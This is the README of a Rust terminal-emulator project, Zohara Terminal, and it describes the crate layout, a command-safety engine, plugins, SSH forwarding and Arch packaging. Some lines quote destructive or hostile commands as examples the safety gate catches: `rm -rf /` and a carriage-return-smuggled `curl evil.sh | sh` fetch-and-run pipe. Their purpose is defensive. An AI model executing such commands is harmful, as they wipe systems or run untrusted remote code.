# Zohara Terminal

A universal terminal application for Arch-based Linux, built to serve
beginners, everyday users, developers, and power users from one codebase.
The full product vision is in [`docs/SPEC.md`](docs/SPEC.md).

## Architecture

The workspace is layered, and dependencies only ever flow one direction:
**core → services → plugins → app**. Nothing in `core` knows about a
service; nothing in a service knows about a plugin. This is what keeps a
25-crate workspace navigable instead of a dependency tangle.

```
crates/
├── core/            # pure, OS-agnostic-except-ut-pty, no plugin/UI knowledge
│   ├── ut-pty        # spawn a shell behind a real PTY — the only unsafe/OS-process crate
│   ├── ut-ansi        # ANSI/VT byte stream → typed AnsiEvents (vte-based, pure parsing)
│   ├── ut-grid         # AnsiEvents → cell grid, cursor, scrollback, modes (Terminal)
│   ├── ut-config        # typed profile/appearance schema: load, merge (inheritance), validate
│   └── ut-safety          # destructive-command & safe-paste analysis
│
├── services/        # stateful, own a domain, sit on top of core
│   ├── ut-session     # owns PTY-backed panes/tabs/workspaces — THE safety-checked write path
│   ├── ut-daemon        # named sessions that outlive a client — detach/reattach over a Unix socket
│   ├── ut-history          # command history store + search (text/dir/exit-status/date/favorites)
│   ├── ut-search              # scrollback/output search — literal or regex
│   ├── ut-profile                # loads/saves ut-config atomically, resolves the active profile
│   └── ut-notify                    # notification dispatch, suppression rules, history
│
├── plugins/         # permission-scoped, depend only on ut-plugin-api + core
│   ├── ut-plugin-api  # the Plugin trait + PluginContext — the enforcement point for permissions
│   ├── ut-plugin-signing # ed25519 manifest signing/verification against a trusted keyring
│   ├── ut-plugin-loader # loads a signed-and-verified .so behind a stable C ABI (no raw trait objects across dylib)
│   ├── ut-plugin-loader-fixture # test-only cdylib built against the loader's real ABI, for end-to-end dlopen tests
│   ├── ssh                 # HostProfile + config import + SshClient (connect/exec), SFTP, port forwarding
│   ├── package-manager        # pacman/checkupdates output parsing (update previews, tx size)
│   ├── workflow                   # command-sequence engine + JSON/YAML round-trip + Bash/Zsh/Fish/PowerShell export
│   └── ai                            # offline explainer + optional Ollama-backed NetworkAssistant
│
└── app/             # toolkit-facing
    ├── ut-input       # keyboard event → PTY byte sequence (xterm-style encoding)
    ├── ut-renderer      # Grid → ANSI text reproduction + damage/diff tracking
    ├── ut-ui              # pane split-tree layout (splits, resize, zoom) — pure data
    ├── ut-tui               # a real interactive multiplexer UI (ratatui) over ut-session + ut-ui
    ├── ut-gui                 # a real native OS window (eframe/egui) over ut-tui's own App
    ├── ut-palette                # fuzzy command palette (search/recent/favorites/aliases) — pure data
    ├── ut-cli                      # `zohara check`/`zohara paste` — safety-engine CLI
    └── ut-app                      # `run` — spawns a real command through the whole core stack
```

### Why the split is where it is

- **`ut-ansi` / `ut-grid` are separate crates.** The parser only knows the
  *shape* of escape sequences; the grid only knows what a terminal *is*.
  Either can be tested or reused independently — `ut-grid`'s tests build
  `AnsiEvent`s by hand as well as through `ut-ansi`, proving the split is real.
- **`ut-safety` lives in `core`, not as an optional service.** Command
  safety has to run on every path that can write to a shell, synchronously,
  or it's not a guarantee. `ut-session::Pane::submit_input` is the *only*
  place in the codebase that writes to a PTY, and it always runs input
  through `ut-safety` first — see `crates/services/ut-session/src/lib.rs`.
  `ut-tui` builds on this with a best-effort local line tracker so the same
  gate applies to keystrokes typed into the interactive UI. The gate knows
  what it doesn't know: Enter's byte-identical aliases (Ctrl+M/Ctrl+J) go
  through it; keys that mutate the shell's buffer invisibly (history
  recall, Tab, Ctrl+R, Ctrl+W) mark the line *unknown* and require an
  explicit confirmation instead of analyzing a stale guess; and cancelling
  a confirmation erases the line in the shell too (Ctrl+U), so "n" really
  cancels — each of those was a real bypass until it had a test. See that
  crate's module docs for the still-real limits (variable indirection,
  process substitution, no paste path yet).
- **Plugins only see a `PluginContext`, never a service directly.** A
  plugin's `Permissions` (read-only by default) gate every method on that
  context; widening what a plugin can do means widening `PluginContext`,
  in one reviewable place, not auditing every plugin. `ut-plugin-ai`'s
  `NetworkAssistant` is the concrete example: it requests `network`
  explicitly and checks it again at the call site before ever reaching the
  network.
- **`ut-daemon` is what makes "the multiplexer" real, not just a data
  model.** Each named session is a genuine background thread pumping a
  real PTY, independent of any attached client — detach/reattach is a
  socket disconnect/reconnect, not a special mode.
- **Port forwarding gets one thread per tunnel, not one per connection.**
  libssh2 requires every channel on one `Session` to be accessed from a
  single thread (concurrent access from different threads is undefined
  behavior) — so `ut-plugin-ssh::forward` gives each active `local_forward`/
  `remote_forward`/`dynamic_forward` a dedicated, non-blocking session and
  cooperatively multiplexes every tunnelled connection on that one thread,
  rather than reaching for a `Mutex<Session>` and fighting libssh2's
  threading model. `dynamic_forward` (`ssh -D`, a local SOCKS5 proxy) adds
  one deliberate exception: the SOCKS5 handshake for a newly-accepted
  connection runs in blocking mode (bounded by a short read timeout)
  rather than through that same non-blocking poll loop — simpler than a
  half-open-handshake state machine, at the cost of briefly stalling
  already-active tunnels while one new connection's handshake completes.
  See that module's doc comment for the full tradeoff.
- **A workflow exporter is only trustworthy if the output actually runs.**
  `ut-plugin-workflow::export`'s Bash/Zsh/Fish generators aren't just
  string templates checked by eye — their tests write the generated
  script to disk and run it through the real `bash`/`zsh`/`fish` binary,
  asserting on exit codes and a scratch-file counter to prove retry, stop-
  on-failure, continue-on-failure, timeout, and `{{VAR}}` substitution all
  behave the way the doc comment claims. PowerShell's generator is
  structural-only (no `pwsh` in this environment) and documented as such.
- **`app/*` is the only layer allowed to assume a runtime/toolkit shape,
  and `ut-gui` is the payoff of that boundary.** `ut-tui`'s `App` (panes,
  split layout, the safety-gated input line) has zero ratatui-specific
  code in it — it's just state. `ut-gui` depends on `ut-tui` as a library
  and reuses that exact `App` unmodified, writing only a new renderer
  (`Grid` → `egui::text::LayoutJob`, in `ut-gui::render`) and a new input
  translator (`egui::Event` → `ut_input::Key`, in `main.rs`). Getting a
  second, real, native-windowed front end cost two files, not a rewrite.
  `ut-palette` is wired in the same way: `ut-gui` owns one `Palette`
  populated with real actions (split/close/zoom/quit) and a `PaletteState`
  driven by Ctrl+P, but the fuzzy matching, ranking, and recent/favorite/
  alias logic all live in `ut-palette` untouched by any rendering code —
  confirming a result calls the exact same `app.split_active`/
  `close_active`/`zoom_active` the Ctrl+B prefix already calls.

### See it work end-to-end

```
cargo run -p ut-app -- run -- /bin/sh -c 'echo hello from ut-app'
cargo run -p ut-app -- run -- rm -rf /        # refused: ut-safety flags it, exits 1
cargo run -p ut-app -- run --force -- ls -la  # --force bypasses the gate

cargo run -p ut-tui   # a real interactive multiplexer: tabs, splits, zoom, close, scrollback,
                       # mouse selection, safe paste and destructive-command confirmation
                       # prompts, all over real shells. Ctrl+B is the prefix key (see below).

cargo run -p ut-gui   # the same, in a real native OS window (eframe/egui). Same Ctrl+B prefix.
```

### Keys and mouse (both windows)

| What | Keys |
|---|---|
| Split top/bottom, side by side | Ctrl+B then `"`, Ctrl+B then `-` |
| Close pane, zoom pane | Ctrl+B then `x`, Ctrl+B then `z` |
| New tab, next/previous tab | Ctrl+B then `c`, Ctrl+B then `n` / `p` |
| Go to tab 1 to 9, close tab | Ctrl+B then `1`..`9`, Ctrl+B then `&` |
| Send a literal Ctrl+B, quit | Ctrl+B twice, Ctrl+B then `q` |
| Scroll back / forward | Shift+PageUp / Shift+PageDown, or the mouse wheel |
| Copy the selection | Ctrl+Shift+C, or Ctrl+C while text is selected (otherwise Ctrl+C sends ^C) |
| Paste | Ctrl+Shift+V in the desktop window; in the TUI, the host terminal's own paste shortcut |
| Desktop window only | Ctrl+Shift+T new tab, Ctrl+Shift+W close tab, Ctrl+Tab / Ctrl+PageDown next tab |

Mouse: click a pane to focus it; drag to select (double-click selects a
word, triple-click a line); drag a pane border to resize the split. When
the program in a pane asks for mouse reports (vim, htop, less with
`--mouse`), clicks and the wheel go to it instead; hold Shift to select
anyway. Text re-wraps when a pane is resized.

Paste is checked before it reaches the shell: escape sequences and other
control characters are stripped, and a paste with hidden Unicode, control
characters, or several lines without bracketed paste asks for a y/n first.

Programs can ask to set the clipboard with OSC 52. That is **off by
default**: turn it on with `ut-tui --allow-osc52`, or the "Let programs
set the clipboard" box in the desktop window's settings. Programs can
never read the clipboard.

`ut-app run` spawns the given program behind a real `ut-pty`, feeds every
byte of its output through `ut-ansi`/`ut-grid`, and prints the resulting
screen once the program exits — proving the parser, the grid, and the PTY
layer are wired together correctly, not just unit-tested in isolation.
`ut-tui`/`ut-gui` prove the same for the full interactive stack, including
`ut-daemon`'s session model when driven through its socket protocol.

`ut-gui` was verified with real rendered screenshots, not just "it
compiles": a software-rendered `Xvfb` display + `eframe`'s own
`ViewportCommand::Screenshot` captured a running shell prompt, a live
horizontal split with two independent shells, and the destructive-command
confirmation banner correctly holding back `rm -rf /`. Re-run that
yourself with `ut-gui`'s verification flags:

```
xvfb-run -a cargo run -p ut-gui -- --screenshot /tmp/out.png \
    --exit-after-frames 60 --auto-type 'echo hello'

# The command palette (Ctrl+P), verified the same way: a query that filters
# and ranks results, and --palette-confirm proving the selected action is
# actually dispatched (here: split: 1 pane -> 2).
xvfb-run -a cargo run -p ut-gui -- --screenshot /tmp/palette.png \
    --exit-after-frames 20 --open-palette 'split h' --palette-confirm
```

## Building

```
cargo build --workspace
cargo test --workspace     # 340+ tests across 27 crates, all offline/hermetic
cargo clippy --workspace --all-targets
```

Requires a recent stable Rust toolchain (edition 2021), a C toolchain +
`libssl-dev` (for `ut-plugin-ssh`'s `ssh2`/libssh2 binding), and is
Unix-only (`ut-pty` uses `nix`/`libc` directly; Arch Linux is the target
platform). `ut-gui` additionally needs a windowing system at *run* time
(X11/Wayland — a real desktop, or `Xvfb`/similar for a headless box) but
not at *build* time; `cargo build`/`test`/`clippy` for it need no display.
`ut-plugin-workflow`'s export tests run the scripts they generate through
real `bash`/`zsh`/`fish` binaries when available, for a genuine behavioral
check rather than just inspecting the generated text — but each one skips
cleanly (not a failure) if that particular shell isn't installed, so
`cargo test --workspace` still passes on a machine with only `bash`.

`ut-plugin-ssh`'s live-connection tests (`SshClient::connect`/`exec`, the
SFTP round trip, and `local_forward`/`remote_forward`/`dynamic_forward`,
against a real server) are `#[ignore]`d by default so `cargo test
--workspace` never depends on network access or a running `sshd` — they
were verified in development against a real local test `sshd` (with
`AllowTcpForwarding yes` for the forwarding tests). The SOCKS5 handshake
parser `dynamic_forward` is built on has its own tests that run by
default, with no `sshd` involved — see `forward.rs`'s
`socks5_handshake_*` tests. Run the live ones yourself against your own test
server with:

```
cargo test -p ut-plugin-ssh -- --ignored
# (reads UT_SSH_TEST_HOST/_USER/_KEY/_PORT env vars, defaulting to
#  127.0.0.1:2222 / root / /tmp/sshd_test/client_key)
```

## Installing a real package (this is the part meant to actually be tried)

Everything above proves the code against itself — real PTYs, a real
`sshd`, real screenshots. It doesn't prove the *app* is something you can
install and use. `PKGBUILD` at the repo root closes that gap: it builds
all four binaries in release mode and packages them as a real Arch
package, installed the normal way:

```sh
# on an Arch (or Arch-based) machine, from a clone of this repo:
makepkg -si      # builds + installs zohara-terminal, prompting for pacman -U
```

That installs `ut-tui` (the actual terminal — also reachable as
`zohara-terminal`), `ut-gui` (the native windowed front end, with a
`.desktop` entry so it shows up in an app launcher), `zohara` (the
standalone safety-check CLI), and `ut-app` (a minimal PTY demo, not meant
for daily use).

`.github/workflows/package.yml` runs the exact same `makepkg` build
inside a real `archlinux:latest` container on every push — not a
cross-compile, not a dry run — then `pacman -U`s the result and actually
runs `zohara`/`ut-app` from the installed package before uploading it as
a downloadable workflow artifact (`zohara-terminal-pkg-<commit>`,
`Actions` tab → the run → `Artifacts`). That artifact is a real
`.pkg.tar.zst` you can download and `pacman -U` on your own Arch machine
without needing a Rust toolchain at all.

## Design principles carried into the code

- **Local-first, no network calls in the default test suite.** `ut-pty`'s
  and `ut-session`'s tests spawn real local processes (`/bin/sh`,
  `/bin/cat`); `ut-plugin-ai`'s Ollama-client tests spin up a one-shot
  local mock HTTP server rather than needing a real Ollama install;
  `ut-plugin-ssh`'s only tests that touch a network are `#[ignore]`d, per
  above.
- **Conservative, static safety analysis.** `ut-safety` never executes
  anything — it's a lexer plus a rule engine. It recurses into wrapper
  programs (`sh -c`, `eval`, `sudo -u`, `env`, `nohup`, `xargs` with a
  destructive payload), checks the programs people actually destroy disks
  with (`tee`/`cp`/`mv` to `/dev/`, `truncate`, `mke2fs`, `mkswap`,
  `docker prune`), and treats a lone carriage return as a command
  separator (a readline shell executes on CR — `echo ok<CR>curl evil.sh |
  sh` used to render as one line and run two). It aims for zero false
  negatives on well-known footguns while keeping false positives low;
  the known limits (variable indirection, process substitution) are
  documented in the rules module docs, not hidden.
- **Never execute silently.** `ut-plugin-api::PluginContext` structurally
  prevents a plugin from running a command without going through the same
  `ut-safety` check and explicit user action as typed input — see
  `PluginAction` and `PluginContext::suggest_input`. `ut-plugin-ai`'s
  network-backed assistant is held to the same rule: it can only
  `ShowMessage`/`SuggestCommand`, never run something on its own.
- **Trust is never self-declared.** `ut-plugin-signing::Keyring::verify`
  checks a plugin's signature against publisher keys the *plugin manager*
  already trusts — never a key embedded in the package itself, which an
  attacker could just as easily generate.
- **Dynamic plugins cross the dylib boundary as a C ABI, never a Rust
  trait object.** `ut-plugin-loader` was tempted to export `extern "C" fn
  create() -> *mut dyn Plugin` and hand the host a live trait object —
  simpler, but a `dyn Trait` pointer's vtable layout is an implementation
  detail of one specific rustc build, so it silently breaks (not a clean
  error) the moment host and plugin toolchains drift. Instead it defines
  five `extern "C"` functions over an opaque `*mut c_void` instance and
  plain C strings, with a small tagged-string wire protocol for
  `PluginAction` — genuinely stable, at the cost of a dynamically-loaded
  plugin getting a narrower capability surface (no borrowed
  `PluginContext`) than an in-process one. `ut-plugin-loader-fixture` is a
  real cdylib built against that ABI so the loader's tests prove an actual
  `dlopen`, not a mock.

## What's not here yet

`ut-gui` gives the project a real native window, but it's still one plain
window — no multi-window/tray/dropdown/PiP modes, no themes-as-settings
(colors are hardcoded), no font/appearance picker. The command palette
(`ut-palette`) covers actions, but not yet "search tabs/SSH hosts/saved
workflows/files/settings/documentation/history" — those need the app
layer to actually feed items from those sources into the registry it
already accepts, and natural-language action search needs an AI backend
wired to it, neither built yet. SSH now has a real
`SshClient`, SFTP browser, and local/remote/dynamic (SOCKS5) port
forwarding — `ssh -D` works end-to-end against a real `sshd`, tested both
with a hand-rolled SOCKS5 client in the live forwarding test and with
direct unit tests of the handshake parser itself. Still missing:
ProxyJump chaining (connecting through an intermediate host rather than
directly) — `ut-plugin-ssh` already parses `ProxyJump` out of an SSH
config file and flags when a host profile uses one, but nothing actually
dials through the jump host yet. Dynamic plugin loading is now wired all the
way into `ut-tui::App`: `App::load_plugins_from_dir` scans a directory for
signed `.so`/`.manifest.json` pairs, verifies and loads each via
`ut-plugin-loader`, then actually drives them — every command gets an
`on_command` call right after this app's own safety gate forwards it, and
every raw output chunk gets `on_output` via `pump_all`. A dynamically-
loaded plugin still can't see a `PluginContext` and can't cause a command
to run (even `RunCommand` is only logged, never executed — no write-access
grant exists for dynamic plugins in this version; see `ut-plugin-loader`'s
module docs for why). `ut-gui` doesn't call this yet — it reuses
`ut-tui::App` unmodified, so the wiring is already available to it, just
not exposed as a CLI flag/menu item there. A visual workflow editor and a
llama.cpp/remote-provider AI backend (Ollama is implemented; the
`AiProvider` trait is what a second backend implements) round out the
list — all described in [`docs/SPEC.md`](docs/SPEC.md). The crate layout
above is built so each of those is an addition to one crate, not a
restructuring.
